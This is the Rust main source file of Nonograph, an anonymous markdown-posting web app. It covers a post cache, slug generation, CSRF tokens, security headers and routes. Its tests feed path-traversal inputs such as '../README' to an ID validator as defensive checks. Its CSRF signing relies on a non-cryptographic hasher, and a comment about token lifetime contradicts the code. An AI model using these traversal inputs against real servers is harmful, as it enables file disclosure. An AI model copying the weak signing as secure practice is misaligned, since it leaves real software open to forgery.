#[macro_use]
extern crate rocket;

mod api;
mod archiver;
mod captcha_guard;
mod config;
mod format;
mod i18n;
mod nojs;
mod parser;
mod save;
mod template;

use config::Config;
use i18n::Strings;
use std::thread;

use chrono::{DateTime, Utc};
use deunicode::deunicode;
use rand::{thread_rng, Rng};
use rocket::{
    fairing::{Fairing, Info, Kind},
    http::{Header, Status},
    response::content,
    Request, Response, State,
};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;

use std::sync::{Arc, Mutex};
use template::TemplateEngine;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub(crate) struct Post {
    pub(crate) id: String,
    pub(crate) title: String,
    pub(crate) author: String,
    pub(crate) content: String,
    pub(crate) raw_content: String,
    pub(crate) created_at: DateTime<Utc>,
}

impl Post {
    fn memory_size(&self) -> usize {
        self.id.len()
            + self.title.len()
            + self.author.len()
            + self.content.len()
            + self.raw_content.len()
            + 64 // Rough estimate for DateTime and struct overhead
    }
}

#[derive(Debug)]
struct CacheEntry {
    post: Post,
    last_accessed: DateTime<Utc>,
    expires_at: Option<DateTime<Utc>>,
}

#[derive(Debug)]
pub(crate) struct PostCache {
    entries: HashMap<String, CacheEntry>,
    reserved_ids: std::collections::HashSet<String>,
    total_size: usize,
    max_size: usize, // 128 MB = 128 * 1024 * 1024
}

impl PostCache {
    fn new(max_size_mb: usize) -> Self {
        PostCache {
            entries: HashMap::new(),
            reserved_ids: std::collections::HashSet::new(),
            total_size: 0,
            max_size: max_size_mb * 1024 * 1024,
        }
    }

    // Add a non-cloning get for read-only access
    fn get_ref(&mut self, post_id: &str) -> Option<&Post> {
        if let Some(entry) = self.entries.get_mut(post_id) {
            if let Some(expires_at) = entry.expires_at {
                if expires_at <= Utc::now() {
                    return None;
                }
            }
            entry.last_accessed = Utc::now();
            Some(&entry.post)
        } else {
            None
        }
    }

    #[cfg(test)]
    fn contains_key(&self, post_id: &str) -> bool {
        self.entries.contains_key(post_id)
    }

    fn id_is_in_use(&self, post_id: &str) -> bool {
        self.entries.contains_key(post_id) || self.reserved_ids.contains(post_id)
    }

    fn reserve_id(&mut self, post_id: &str) -> bool {
        !self.id_is_in_use(post_id) && self.reserved_ids.insert(post_id.to_string())
    }

    fn release_id(&mut self, post_id: &str) {
        self.reserved_ids.remove(post_id);
    }

    pub(crate) fn insert(&mut self, post_id: String, post: Post) {
        let post_size = post.memory_size();

        // Remove existing entry if it exists
        if let Some(old_entry) = self.entries.remove(&post_id) {
            self.total_size -= old_entry.post.memory_size();
            println!("Nonograph: Cache UPDATE for post: {}", post_id);
        } else {
            println!("Nonograph: Cache INSERT for post: {}", post_id);
        }

        // Add new entry size
        self.total_size += post_size;

        // Evict oldest entries if over limit
        let mut evicted_count = 0;
        while self.total_size > self.max_size && !self.entries.is_empty() {
            self.evict_oldest();
            evicted_count += 1;
        }

        if evicted_count > 0 {
            println!(
                "Nonograph: Cache EVICT {} old posts to stay under 128MB limit",
                evicted_count
            );
        }

        // Insert new entry
        let entry = CacheEntry {
            post,
            last_accessed: Utc::now(),
            expires_at: None,
        };

        self.entries.insert(post_id.clone(), entry);
        println!(
            "Nonograph: Cache now contains {} posts, total size: {}",
            self.entries.len(),
            crate::format::size(self.total_size as u64),
        );
    }

    pub(crate) fn insert_ephemeral(
        &mut self,
        post_id: String,
        post: Post,
        ttl: std::time::Duration,
    ) {
        let post_size = post.memory_size();

        if let Some(old_entry) = self.entries.remove(&post_id) {
            self.total_size -= old_entry.post.memory_size();
        }
        self.total_size += post_size;

        while self.total_size > self.max_size && !self.entries.is_empty() {
            self.evict_oldest();
        }

        let expires_at =
            Utc::now() + chrono::Duration::from_std(ttl).unwrap_or(chrono::Duration::seconds(120));
        let entry = CacheEntry {
            post,
            last_accessed: Utc::now(),
            expires_at: Some(expires_at),
        };

        self.entries.insert(post_id.clone(), entry);
        println!("Nonograph: tarpit EPHEMERAL insert for post: {}", post_id);
    }

    fn evict_oldest(&mut self) {
        if let Some(oldest_id) = self.find_oldest_entry() {
            if let Some(old_entry) = self.entries.remove(&oldest_id) {
                self.total_size -= old_entry.post.memory_size();
                println!(
                    "Nonograph: Cache EVICT for post: {} (freed: {} KB)",
                    oldest_id,
                    old_entry.post.memory_size() / 1024
                );
            }
        }
    }

    fn find_oldest_entry(&self) -> Option<String> {
        self.entries
            .iter()
            .min_by_key(|(_, entry)| entry.last_accessed)
            .map(|(id, _)| id.clone())
    }

    fn purge_deleted(&mut self) {
        let now = Utc::now();
        let stale: Vec<String> = self
            .entries
            .iter()
            .filter(|(id, entry)| match entry.expires_at {
                Some(expires_at) => expires_at <= now,
                None => !std::path::Path::new(&format!("content/{}.md", id)).exists(),
            })
            .map(|(id, _)| id.clone())
            .collect();

        for id in stale {
            if let Some(entry) = self.entries.remove(&id) {
                self.total_size -= entry.post.memory_size();
                println!("Nonograph: Cache EVICT for post: {}.md", id);
            }
        }
    }
}

pub(crate) type PostStorage = Arc<Mutex<PostCache>>;

struct AcceptLanguage(Option<String>);

impl AcceptLanguage {
    fn not_found(&self, strings: &Strings) -> content::RawHtml<String> {
        content::RawHtml(not_found_html(strings, self.0.as_deref()))
    }
}

#[rocket::async_trait]
impl<'r> rocket::request::FromRequest<'r> for AcceptLanguage {
    type Error = std::convert::Infallible;

    async fn from_request(req: &'r Request<'_>) -> rocket::request::Outcome<Self, Self::Error> {
        let header = req.headers().get_one("Accept-Language").map(str::to_string);
        rocket::request::Outcome::Success(AcceptLanguage(header))
    }
}

#[get("/")]
fn index(
    config: &State<Config>,
    strings: &State<Strings>,
    accept_language: AcceptLanguage,
) -> content::RawHtml<String> {
    let engine = TemplateEngine::new("templates");
    let mut context = strings.context_for(accept_language.0.as_deref());

    context.insert("error".to_string(), "".to_string());
    context.insert("success".to_string(), "".to_string());
    context.insert(
        "title_max_length".to_string(),
        config.limits.title_max_length.to_string(),
    );
    context.insert(
        "alias_max_length".to_string(),
        config.limits.alias_max_length.to_string(),
    );
    context.insert(
        "content_max_length".to_string(),
        config.limits.content_max_length.to_string(),
    );

    let csrf_token = if config.security.csrf_protection_enabled {
        generate_csrf_token_with_timestamp()
    } else {
        String::new()
    };
    context.insert("csrf_token".to_string(), csrf_token);

    match engine.render_with_defaults("home", &context) {
        Ok(html) => content::RawHtml(html),
        Err(e) => content::RawHtml(format!("Template error: {}", e)),
    }
}

struct OnionLocationFairing {
    onion_url: String,
}

#[rocket::async_trait]
impl Fairing for OnionLocationFairing {
    fn info(&self) -> Info {
        Info {
            name: "Onion-Location header",
            kind: Kind::Response,
        }
    }

    async fn on_response<'r>(&self, request: &'r Request<'_>, response: &mut Response<'r>) {
        if !response.status().class().is_success() {
            return;
        }
        let is_html = response
            .content_type()
            .map(|ct| ct.is_html())
            .unwrap_or(false);
        if !is_html {
            return;
        }

        let host_is_onion = request
            .host()
            .map(|h| h.domain().as_str().ends_with(".onion"))
            .unwrap_or(false);
        let forwarded_https = request
            .headers()
            .get_one("X-Forwarded-Proto")
            .map(|p| p.eq_ignore_ascii_case("https"))
            .unwrap_or(false);
        if !host_is_onion && !forwarded_https {
            return;
        }

        response.set_header(Header::new("Onion-Location", self.onion_url.clone()));
    }
}

// Add security headers to every response.
struct SecurityHeadersFairing;

#[rocket::async_trait]
impl Fairing for SecurityHeadersFairing {
    fn info(&self) -> Info {
        Info {
            name: "Security headers (CSP et al.)",
            kind: Kind::Response,
        }
    }

    async fn on_response<'r>(&self, _request: &'r Request<'_>, response: &mut Response<'r>) {
        // Strip server info to stop the script kiddies AI bots
        response.remove_header("Server");
        // TODO: Refactor HTML and remove unsafe-inline.
        response.set_header(Header::new(
            "Content-Security-Policy",
            "default-src 'self'; \
             base-uri 'self'; \
             form-action 'self'; \
             frame-ancestors 'self'; \
             img-src 'self' https: http: data:; \
             media-src 'self' https: http:; \
             object-src 'none'; \
             script-src 'self' 'unsafe-inline'; \
             script-src-attr 'none'; \
             style-src 'self' https: 'unsafe-inline'",
        ));
        response.set_header(Header::new("Cross-Origin-Opener-Policy", "same-origin"));
        response.set_header(Header::new("Cross-Origin-Resource-Policy", "same-origin"));
        response.set_header(Header::new("Origin-Agent-Cluster", "?1"));
        response.set_header(Header::new("Referrer-Policy", "no-referrer"));
        response.set_header(Header::new(
            "Strict-Transport-Security",
            "max-age=15552000; includeSubDomains",
        ));
        response.set_header(Header::new("X-Content-Type-Options", "nosniff"));
        response.set_header(Header::new("X-DNS-Prefetch-Control", "off"));
        response.set_header(Header::new("X-Download-Options", "noopen"));
        response.set_header(Header::new("X-Frame-Options", "SAMEORIGIN"));
        response.set_header(Header::new("X-Permitted-Cross-Domain-Policies", "none"));
        response.set_header(Header::new("X-XSS-Protection", "0"));
        response.set_header(Header::new("Cache-Control", "no-store, max-age=0"));
    }
}

/// Maximum length of a post identifier, matching typical filesystem limits on
/// a single path component.
const MAX_POST_ID_LEN: usize = 255;

/// Returns `true` if `id` is a well-formed post identifier.
///
/// A valid identifier is a non-empty, length-bounded slug composed only of
/// ASCII letters, digits, hyphens, and underscores. Every identifier the
/// application produces satisfies this: [`generate_post_id`] emits
/// `[a-z0-9-]`, the static pages are lowercase words, and the Telegraph
/// archiver yields `[A-Za-z0-9_-]` slugs.
///
/// This is the trust boundary for untrusted path input. Because `.`, `/`, and
/// `\` are all rejected, a value that passes this check cannot express a
/// path-traversal sequence such as `../`, so it can be safely interpolated
/// into a `content/{id}.md` path.
fn is_valid_post_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= MAX_POST_ID_LEN
        && id
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
}

#[derive(Debug)]
enum PublishError {
    NoAvailableSlots,
    Save(std::io::Error),
}

fn post_id_slug(title: &str) -> String {
    let transliterated_title = deunicode(title);
    let title_slug: String = transliterated_title
        .trim()
        .to_lowercase()
        .chars()
        .filter_map(|c| {
            if c.is_alphanumeric() {
                Some(c)
            } else if c.is_whitespace() || c == '-' || c == '_' {
                Some('-')
            } else {
                None
            }
        })
        .collect::<String>()
        .split('-')
        .filter(|s| !s.is_empty())
        .collect::<Vec<&str>>()
        .join("-");

    let max_slug_length = 250 - 10 - 1;
    let final_slug = if title_slug.len() > max_slug_length {
        let truncate_to = max_slug_length.saturating_sub(4);
        if truncate_to > 0 {
            let truncated = &title_slug[..truncate_to];
            let last_dash = truncated.rfind('-').unwrap_or(truncated.len());
            format!("{}-etc", &title_slug[..last_dash])
        } else {
            "etc".to_string()
        }
    } else {
        title_slug
    };

    let mut final_slug = final_slug;
    if final_slug.len() < 3 {
        let mut rng = thread_rng();
        while final_slug.len() < 3 {
            let chars = b"abcdefghijklmnopqrstuvwxyz0123456789";
            final_slug.push(chars[rng.gen_range(0..chars.len())] as char);
        }
    }
    final_slug
}

fn post_id_for_slot(slug: &str, date: &str, slot: usize) -> String {
    if slot == 0 {
        format!("{}-{}", slug, date)
    } else {
        format!("{}-{}-{}", slug, date, slot)
    }
}

#[cfg(test)]
pub(crate) fn generate_post_id(title: &str, storage: &PostStorage) -> Result<String, String> {
    let posts = storage.lock().unwrap();
    find_available_post_id(title, &posts, ".")
}

fn find_available_post_id(
    title: &str,
    posts: &PostCache,
    base_dir: &str,
) -> Result<String, String> {
    let slug = post_id_slug(title);
    let date = Utc::now().format("%m-%d-%Y").to_string();

    for slot in 0..1000 {
        let post_id = post_id_for_slot(&slug, &date, slot);
        if !posts.id_is_in_use(&post_id) && !save::post_file_exists_in_dir(&post_id, base_dir) {
            return Ok(post_id);
        }
    }

    Err("All slots for this title and date are taken. Please choose another title.".to_string())
}

fn publish_ephemeral_post(
    title: &str,
    post: Post,
    storage: &PostStorage,
) -> Result<String, String> {
    let mut posts = storage.lock().unwrap();
    let post_id = find_available_post_id(title, &posts, ".")?;
    posts.insert_ephemeral(post_id.clone(), post, std::time::Duration::from_secs(120));
    Ok(post_id)
}

fn publish_post(title: &str, post: Post, storage: &PostStorage) -> Result<String, PublishError> {
    publish_post_in_dir(title, post, storage, ".")
}

fn publish_post_in_dir(
    title: &str,
    mut post: Post,
    storage: &PostStorage,
    base_dir: &str,
) -> Result<String, PublishError> {
    let slug = post_id_slug(title);
    let date = post.created_at.format("%m-%d-%Y").to_string();

    for slot in 0..1000 {
        let post_id = post_id_for_slot(&slug, &date, slot);
        if !storage.lock().unwrap().reserve_id(&post_id) {
            continue;
        }
        post.id = post_id.clone();

        let result = save::save_post_to_file_in_dir(&post, base_dir);
        let mut posts = storage.lock().unwrap();
        posts.release_id(&post_id);

        match result {
            Ok(()) => {
                posts.insert(post_id.clone(), post);
                return Ok(post_id);
            }
            Err(error) if error.kind() == std::io::ErrorKind::AlreadyExists => continue,
            Err(error) => return Err(PublishError::Save(error)),
        }
    }

    Err(PublishError::NoAvailableSlots)
}

fn generate_csrf_token() -> String {
    use rand::Rng;
    let mut rng = rand::thread_rng();
    (0..32)
        .map(|_| format!("{:02x}", rng.gen::<u8>()))
        .collect::<String>()
}

fn csrf_secret() -> u64 {
    use std::sync::OnceLock;
    static SECRET: OnceLock<u64> = OnceLock::new();
    *SECRET.get_or_init(|| {
        use rand::Rng;
        rand::thread_rng().gen::<u64>()
    })
}

fn csrf_sign(data: &str) -> u64 {
    use std::collections::hash_map::DefaultHasher;
    use std::hash::{Hash, Hasher};
    let mut hasher = DefaultHasher::new();
    csrf_secret().hash(&mut hasher);
    data.hash(&mut hasher);
    csrf_secret().hash(&mut hasher);
    hasher.finish()
}

fn generate_csrf_token_with_timestamp() -> String {
    use std::time::{SystemTime, UNIX_EPOCH};
    let timestamp = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();
    let random_part = generate_csrf_token();
    let combined = format!("{}:{}", timestamp, random_part);

    let hash = csrf_sign(&combined);

    format!("{}.{:x}", combined, hash)
}

const MAX_CSRF_TOKEN_LEN: usize = 120;

pub(crate) fn is_valid_csrf_token(token: &str) -> bool {
    if token.is_empty() || token.len() > MAX_CSRF_TOKEN_LEN {
        return false;
    }

    // Split token into data and hash parts
    let parts: Vec<&str> = token.split('.').collect();
    if parts.len() != 2 {
        return false;
    }

    let data = parts[0];
    let provided_hash = parts[1];

    // Recreate hash from data
    let expected_hash = format!("{:x}", csrf_sign(data));

    // Verify hash matches
    if provided_hash != expected_hash {
        return false;
    }

    // Check timestamp (token expires after 1 hour)
    let data_parts: Vec<&str> = data.split(':').collect();
    if data_parts.len() != 2 {
        return false;
    }

    if let Ok(timestamp) = data_parts[0].parse::<u64>() {
        use std::time::{SystemTime, UNIX_EPOCH};
        let current_time = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_secs();

        // Token is valid for 24 hours
        current_time.saturating_sub(timestamp) < 86400
    } else {
        false
    }
}

struct Frontmatter {
    title: String,
    author: String,
    created_at: DateTime<Utc>,
    generator: Option<String>,
    origin: Option<String>,
    raw_content: String,
}

#[derive(Serialize)]
struct PageMetadata {
    id: String,
    title: String,
    alias: String,
    date: String,
    generator: Option<String>,
    origin: Option<String>,
    content: String,
}

fn parse_yaml_frontmatter(file_content: &str) -> Option<Frontmatter> {
    let after_open = file_content.strip_prefix("---\n")?;

    let closing_pos = after_open.find("\n---\n")?;
    let frontmatter_block = &after_open[..closing_pos];
    let after_closing = &after_open[(closing_pos + 5)..]; // skip "\n---\n"
    let raw_content = after_closing.strip_prefix('\n').unwrap_or(after_closing);

    let mut title = String::from("Untitled");
    let mut author = String::new();
    let mut date_str = String::new();
    let mut generator = None;
    let mut origin = None;

    for line in frontmatter_block.lines() {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        if let Some(value) = line.strip_prefix("title:") {
            title = parser::sanitize_text(value.trim());
        } else if let Some(value) = line.strip_prefix("date:") {
            date_str = value.trim().to_string();
        } else if let Some(value) = line.strip_prefix("author:") {
            author = parser::sanitize_text(value.trim());
        } else if let Some(value) = line.strip_prefix("generator:") {
            let value = parser::sanitize_text(value.trim());
            if !value.is_empty() {
                generator = Some(value);
            }
        } else if let Some(value) = line.strip_prefix("origin:") {
            let value = parser::sanitize_text(value.trim());
            if !value.is_empty() {
                origin = Some(value);
            }
        }
    }

    let created_at = chrono::NaiveDate::parse_from_str(&date_str, "%Y-%m-%d")
        .ok()
        .and_then(|date| date.and_hms_opt(0, 0, 0))
        .map(|datetime| DateTime::<Utc>::from_naive_utc_and_offset(datetime, Utc))
        .unwrap_or_else(|| Utc::now());

    Some(Frontmatter {
        title,
        author,
        created_at,
        generator,
        origin,
        raw_content: raw_content.to_string(),
    })
}

fn parse_legacy_frontmatter(file_content: &str) -> Option<Frontmatter> {
    let lines: Vec<&str> = file_content.splitn(4, '\n').collect();
    if lines.len() < 4 {
        return None;
    }

    let (date_str, author) = if let Some(pipe_pos) = lines[0].find(" | ") {
        (
            lines[0][..pipe_pos].to_string(),
            parser::sanitize_text(&lines[0][(pipe_pos + 3)..]),
        )
    } else {
        (lines[0].to_string(), "".to_string())
    };

    let created_at = chrono::NaiveDate::parse_from_str(&date_str, "%B %d, %Y")
        .ok()
        .and_then(|date| date.and_hms_opt(0, 0, 0))
        .map(|datetime| DateTime::<Utc>::from_naive_utc_and_offset(datetime, Utc))
        .unwrap_or_else(|| Utc::now());

    let title = parser::sanitize_text(lines[2].strip_prefix("# ").unwrap_or("Untitled"));
    let raw_content = lines[3].to_string();

    Some(Frontmatter {
        title,
        author,
        created_at,
        generator: None,
        origin: None,
        raw_content,
    })
}

type ViewPostOk = rocket::Either<
    content::RawHtml<String>,
    rocket::Either<content::RawText<String>, content::RawJson<String>>,
>;

#[get("/<post_id>")]
fn view_post(
    post_id: &str,
    storage: &State<PostStorage>,
    config: &State<Config>,
    strings: &State<Strings>,
    accept_language: AcceptLanguage,
) -> Result<
    ViewPostOk,
    (
        Status,
        rocket::Either<content::RawText<String>, content::RawHtml<String>>,
    ),
> {
    let is_raw_request = post_id.ends_with(".md");
    let is_json_request = post_id.ends_with(".json");
    let actual_post_id = if is_raw_request {
        post_id.strip_suffix(".md").unwrap()
    } else if is_json_request {
        post_id.strip_suffix(".json").unwrap()
    } else {
        &post_id
    };

    // Reject identifiers that could escape the content directory before any
    // filesystem access takes place. See `is_valid_post_id`.
    if !is_valid_post_id(actual_post_id) {
        return Err((
            Status::NotFound,
            rocket::Either::Right(accept_language.not_found(strings)),
        ));
    }

    if is_raw_request {
        let file_path = format!("content/{}.md", actual_post_id);
        return match std::fs::read_to_string(&file_path) {
            Ok(raw_bytes) => Ok(rocket::Either::Right(rocket::Either::Left(
                content::RawText(raw_bytes),
            ))),
            Err(_) => Err((
                Status::NotFound,
                rocket::Either::Left(content::RawText("Page not found".to_string())),
            )),
        };
    }

    if is_json_request {
        let file_path = format!("content/{}.md", actual_post_id);
        let file_content = match std::fs::read_to_string(&file_path) {
            Ok(content) => content,
            Err(_) => {
                return Err((
                    Status::NotFound,
                    rocket::Either::Left(content::RawText("Page not found".to_string())),
                ))
            }
        };

        let parsed = if file_content.starts_with("---\n") {
            parse_yaml_frontmatter(&file_content)
        } else {
            parse_legacy_frontmatter(&file_content)
        };

        return match parsed.and_then(|fm| {
            let metadata = PageMetadata {
                id: actual_post_id.to_string(),
                title: fm.title,
                alias: fm.author,
                date: fm.created_at.format("%Y-%m-%d").to_string(),
                generator: fm.generator,
                origin: fm.origin,
                content: fm.raw_content,
            };
            serde_json::to_string(&metadata).ok()
        }) {
            Some(json) => Ok(rocket::Either::Right(rocket::Either::Right(
                content::RawJson(json),
            ))),
            None => Err((
                Status::NotFound,
                rocket::Either::Left(content::RawText("Page not found".to_string())),
            )),
        };
    }

    // Try to load from memory first with minimal lock time
    let post_from_memory = {
        let mut posts = storage.lock().unwrap();
        // Use the non-cloning get_ref for better performance
        if let Some(post_ref) = posts.get_ref(actual_post_id) {
            Some(post_ref.clone()) // Only clone when we actually found it
        } else {
            None
        }
    };

    let post = match post_from_memory {
        Some(post) => Some(post),
        None => {
            if save::post_file_exists(actual_post_id) {
                if let Ok(file_content) =
                    std::fs::read_to_string(format!("content/{}.md", actual_post_id))
                {
                    let parsed = if file_content.starts_with("---\n") {
                        parse_yaml_frontmatter(&file_content)
                    } else {
                        parse_legacy_frontmatter(&file_content)
                    };

                    if let Some(fm) = parsed {
                        let new_post = Post {
                            id: actual_post_id.to_string(),
                            title: fm.title,
                            author: fm.author,
                            content: parser::render_markdown_with_config(&fm.raw_content, &config),
                            raw_content: fm.raw_content,
                            created_at: fm.created_at,
                        };

                        {
                            let mut posts_write = storage.lock().unwrap();
                            posts_write.insert(actual_post_id.to_string(), new_post.clone());
                        }

                        Some(new_post)
                    } else {
                        None
                    }
                } else {
                    None
                }
            } else {
                None
            }
        }
    };

    match post {
        Some(post) => {
            let engine = TemplateEngine::new("templates");
            let mut context = HashMap::new();

            let rendered_content = post.content.clone();

            context.insert("title".to_string(), post.title.clone());
            context.insert("content".to_string(), rendered_content);
            context.insert("raw_content".to_string(), post.raw_content.clone());
            let author = if post.author.is_empty() {
                "Anonymous".to_string()
            } else {
                post.author.clone()
            };
            context.insert("author".to_string(), author);

            let author_display = if post.author.is_empty() {
                "Anonymous · ".to_string()
            } else {
                format!("{} · ", post.author)
            };
            context.insert("author_display".to_string(), author_display);

            context.insert(
                "created_at".to_string(),
                crate::format::display(post.created_at),
            );
            context.insert(
                "created_at_iso".to_string(),
                crate::format::iso(post.created_at),
            );
            context.insert("post_id".to_string(), actual_post_id.to_string());

            // OpenGraph variables
            context.insert("url".to_string(), format!("/{}", actual_post_id));

            let description = if post.raw_content.chars().count() > 160 {
                let truncated: String = post.raw_content.chars().take(160).collect();
                format!("{}...", parser::html_attr_escape(&truncated))
            } else {
                post.raw_content.clone()
            };
            context.insert("description".to_string(), description);

            match engine.render("post", &context) {
                Ok(html) => Ok(rocket::Either::Left(content::RawHtml(html))),
                Err(e) => Ok(rocket::Either::Left(content::RawHtml(format!(
                    "Template error: {}",
                    e
                )))),
            }
        }
        None => Err((
            Status::NotFound,
            rocket::Either::Right(accept_language.not_found(strings)),
        )),
    }
}

#[get("/markup")]
fn markup_page(
    config: &State<Config>,
    strings: &State<Strings>,
    accept_language: AcceptLanguage,
) -> Result<content::RawHtml<String>, (Status, content::RawHtml<String>)> {
    serve_static_page("markup", config, strings, accept_language)
}

#[get("/legal")]
fn legal_page(
    config: &State<Config>,
    strings: &State<Strings>,
    accept_language: AcceptLanguage,
) -> Result<content::RawHtml<String>, (Status, content::RawHtml<String>)> {
    serve_static_page("legal", config, strings, accept_language)
}

#[get("/about")]
fn about_page(
    config: &State<Config>,
    strings: &State<Strings>,
    accept_language: AcceptLanguage,
) -> Result<content::RawHtml<String>, (Status, content::RawHtml<String>)> {
    serve_static_page("about", config, strings, accept_language)
}

#[get("/robots.txt")]
fn robots_txt() -> content::RawText<&'static str> {
    content::RawText(
        "User-agent: *\n\
         Disallow: /\n\
         \n\
         # Allow specific paths\n\
         Allow: /api\n\
         Allow: /legal\n\
         Allow: /about\n\
         Allow: /markup\n",
    )
}

#[get("/nojs")]
fn nojs_index(
    config: &State<Config>,
    strings: &State<Strings>,
    accept_language: AcceptLanguage,
) -> content::RawHtml<String> {
    let html = index(config, strings, accept_language).0;
    let clean_html = nojs::strip_javascript(&html);
    content::RawHtml(clean_html)
}

#[get("/nojs/<post_id>")]
fn nojs_view_post(
    post_id: &str,
    storage: &State<PostStorage>,
    config: &State<Config>,
    strings: &State<Strings>,
    accept_language: AcceptLanguage,
) -> Result<
    ViewPostOk,
    (
        Status,
        rocket::Either<content::RawText<String>, content::RawHtml<String>>,
    ),
> {
    match view_post(post_id, storage, config, strings, accept_language) {
        Ok(rocket::Either::Left(content::RawHtml(html))) => {
            let clean_html = nojs::strip_javascript(&html);
            let fixed_html = clean_html
                .replace(
                    &format!(r#"href="/nojs/{}"#, post_id),
                    &format!(r#"href="/{}"#, post_id),
                )
                .replace(r#"target="_blank">nojs</a>"#, r#"target="_blank">js</a>"#);
            Ok(rocket::Either::Left(content::RawHtml(fixed_html)))
        }
        // Raw markdown (.md) and JSON (.json) pass through unchanged.
        Ok(other) => Ok(other),
        Err(error) => Err(error),
    }
}

const NOT_FOUND_TEMPLATE: &str = include_str!("../templates/404.html");

fn not_found_html(strings: &Strings, accept_language: Option<&str>) -> String {
    let mut html = NOT_FOUND_TEMPLATE.to_string();
    for (key, value) in strings.context_for(accept_language) {
        html = html.replace(&format!("{{{{{}}}}}", key), &value);
    }
    html
}

fn serve_static_page(
    page_name: &str,
    config: &State<Config>,
    strings: &State<Strings>,
    accept_language: AcceptLanguage,
) -> Result<content::RawHtml<String>, (Status, content::RawHtml<String>)> {
    let file_path = format!("content/{}.md", page_name);

    match std::fs::read_to_string(&file_path) {
        Ok(file_content) => {
            let parsed = if file_content.starts_with("---\n") {
                parse_yaml_frontmatter(&file_content)
            } else {
                parse_legacy_frontmatter(&file_content)
            };

            if let Some(fm) = parsed {
                let rendered_content =
                    parser::render_markdown_with_config(&fm.raw_content, &config);

                let engine = TemplateEngine::new("templates");
                let mut context = HashMap::new();
                context.insert("title".to_string(), fm.title);
                context.insert("content".to_string(), rendered_content);
                context.insert(
                    "created_at".to_string(),
                    crate::format::display(fm.created_at),
                );
                context.insert("author".to_string(), fm.author);
                context.insert("author_display".to_string(), String::new());
                context.insert(
                    "created_at_iso".to_string(),
                    crate::format::iso(fm.created_at),
                );
                context.insert("url".to_string(), format!("/{}", page_name));
                context.insert("description".to_string(), String::new());
                context.insert("post_id".to_string(), page_name.to_string());

                match engine.render("post", &context) {
                    Ok(html) => Ok(content::RawHtml(html)),
                    Err(e) => Ok(content::RawHtml(format!("Template error: {}", e))),
                }
            } else {
                Ok(content::RawHtml(format!(
                    "<h1>Error</h1><p>Invalid file format for {}</p>",
                    page_name
                )))
            }
        }
        Err(_) => Err((Status::NotFound, accept_language.not_found(strings))),
    }
}

fn not_found_for_request(req: &Request<'_>) -> content::RawHtml<String> {
    let strings = req.rocket().state::<Strings>().cloned().unwrap_or_default();
    let accept_language = req.headers().get_one("Accept-Language");
    content::RawHtml(not_found_html(&strings, accept_language))
}

#[catch(404)]
fn not_found_catcher(req: &Request<'_>) -> content::RawHtml<String> {
    not_found_for_request(req)
}

#[catch(400)]
fn bad_request_catcher(req: &Request<'_>) -> content::RawHtml<String> {
    not_found_for_request(req)
}

fn start_cache_purge_worker(storage: PostStorage, interval_mins: u64) {
    thread::spawn(move || loop {
        thread::sleep(std::time::Duration::from_secs(interval_mins * 60));
        let mut cache = storage.lock().unwrap();
        cache.purge_deleted();
    });
}

#[rocket::main]
async fn main() -> Result<(), rocket::Error> {
    let args: Vec<String> = std::env::args().collect();

    if args.len() > 1 && args[1] == "archive" {
        if args.len() < 3 {
            eprintln!("Nonograph: Usage: cargo run archive <telegraph_url>");
            std::process::exit(1);
        }

        let url = &args[2];
        let archiver = archiver::TelegraphArchiver::new();

        match archiver.archive_url(url).await {
            Ok(nonograph_url) => {
                println!("Nonograph: Successfully archived Telegraph page!");
                println!("Nonograph: View at: http://localhost:8009{}", nonograph_url);
            }
            Err(e) => {
                eprintln!("Nonograph: Error archiving page: {}", e);
                std::process::exit(1);
            }
        }

        return Ok(());
    }

    // Default behavior - launch web server
    let _rocket = rocket().launch().await?;
    Ok(())
}

fn rocket() -> rocket::Rocket<rocket::Build> {
    use rocket::data::{Limits, ToByteUnit};

    let config = Config::load_with_logging();
    let strings = Strings::load_with_logging();

    let limits = Limits::default()
        .limit("form", config.form_data_limit_bytes().bytes())
        .limit("data-form", config.form_data_limit_bytes().bytes())
        .limit("string", config.form_data_limit_bytes().bytes());

    let storage = Arc::new(Mutex::new(PostCache::new(config.cache.max_cache_size_mb)));
    start_cache_purge_worker(Arc::clone(&storage), config.cache.cache_purge_interval_mins);

    let onion_url = config.resolve_onion_url();
    match &onion_url {
        Some(url) => println!("Nonograph: Onion-Location advertising enabled: {}", url),
        None => {
            println!("Nonograph: Onion-Location disabled (no onion URL configured or detected)")
        }
    }

    let mut rocket = rocket::build()
        .configure(rocket::Config {
            limits,
            port: config.server.port,
            address: config
                .server
                .address
                .parse()
                .unwrap_or("127.0.0.1".parse().unwrap()),
            ..rocket::Config::default()
        })
        .attach(SecurityHeadersFairing)
        .manage(storage)
        .manage(config)
        .manage(strings)
        .mount(
            "/",
            routes![
                index,
                api::create_post,
                api::page_limits,
                view_post,
                markup_page,
                legal_page,
                about_page,
                api::api_page,
                robots_txt,
                nojs_index,
                nojs_view_post
            ],
        )
        .register("/", catchers![not_found_catcher, bad_request_catcher]);

    if let Some(url) = onion_url {
        rocket = rocket.attach(OnionLocationFairing { onion_url: url });
    }

    rocket
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_post_id_generation() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        let id1 = generate_post_id("Hello World", &storage).unwrap();
        assert!(id1.contains("hello-world"));
        assert!(id1.contains(&Utc::now().format("%m-%d-%Y").to_string()));

        // Test with special characters
        let id2 = generate_post_id("Hello, World! & More", &storage).unwrap();
        assert!(id2.contains("hello-world-more"));
    }

    #[test]
    fn test_is_valid_post_id_accepts_generated_ids() {
        // Slugs produced by generate_post_id and the static pages.
        assert!(is_valid_post_id("hello-world-09-01-2026"));
        assert!(is_valid_post_id("hello-world-09-01-2026-3"));
        assert!(is_valid_post_id("ab12-09-01-2026"));
        assert!(is_valid_post_id("about"));
        // Telegraph archiver slugs may contain uppercase and underscores.
        assert!(is_valid_post_id("Sample-Page-12-15"));
        assert!(is_valid_post_id("some_post_1"));
    }

    #[test]
    fn test_is_valid_post_id_rejects_traversal() {
        // Path separators and dot segments must never be accepted, in any
        // form the router can deliver after percent-decoding.
        assert!(!is_valid_post_id(""));
        assert!(!is_valid_post_id(".."));
        assert!(!is_valid_post_id("../README"));
